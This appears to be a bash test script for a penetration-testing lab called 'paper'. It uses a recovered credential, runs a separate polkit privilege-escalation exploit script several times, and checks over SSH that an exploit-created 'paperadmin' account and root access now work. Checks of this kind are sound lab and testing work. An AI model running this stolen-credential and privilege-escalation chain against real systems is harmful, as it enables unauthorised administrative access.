#!/usr/bin/env bash
set -Eeuo pipefail

: "${TARGET_IP:?TARGET_IP is required}"
: "${RECOVERED_CREDENTIAL_FILE:?RECOVERED_CREDENTIAL_FILE is required}"
: "${ADMIN_PASSWORD:?ADMIN_PASSWORD is required}"

export TARGET_IP RECOVERED_CREDENTIAL_FILE
bash labs/paper/tests/web-smoke.sh
bash labs/paper/tests/user-e2e.sh

DWIGHT_PASSWORD=$(cat "$RECOVERED_CREDENTIAL_FILE")
test -n "$DWIGHT_PASSWORD"

PASSWORD="$DWIGHT_PASSWORD" TARGET_IP="$TARGET_IP" bash labs/paper/tests/polkit-copy.sh

sshpass -p "$DWIGHT_PASSWORD" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  "dwight@$TARGET_IP" 'if getent passwd paperadmin >/dev/null; then echo "paperadmin existed before the exploit" >&2; exit 1; fi'

for attempt in $(seq 1 10); do
  echo "[polkit] exploit attempt $attempt/10"
  PASSWORD="$DWIGHT_PASSWORD" ADMIN_PASSWORD="$ADMIN_PASSWORD" USER=dwight TARGET_IP="$TARGET_IP" \
    bash labs/paper/tests/polkit-run.sh || true
  if sshpass -p "$ADMIN_PASSWORD" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      "paperadmin@$TARGET_IP" 'test "$(id -un)" = paperadmin' >/dev/null 2>&1; then
    echo '[polkit] exploit-created administrator authenticates over SSH'
    break
  fi
  if [ "$attempt" -eq 10 ]; then
    echo '[polkit] administrator authentication did not succeed after ten attempts' >&2
    exit 1
  fi
  sleep 1
done

PASSWORD="$ADMIN_PASSWORD" ADMIN_PASSWORD="$ADMIN_PASSWORD" TARGET_IP="$TARGET_IP" \
  bash labs/paper/tests/polkit-root-check.sh
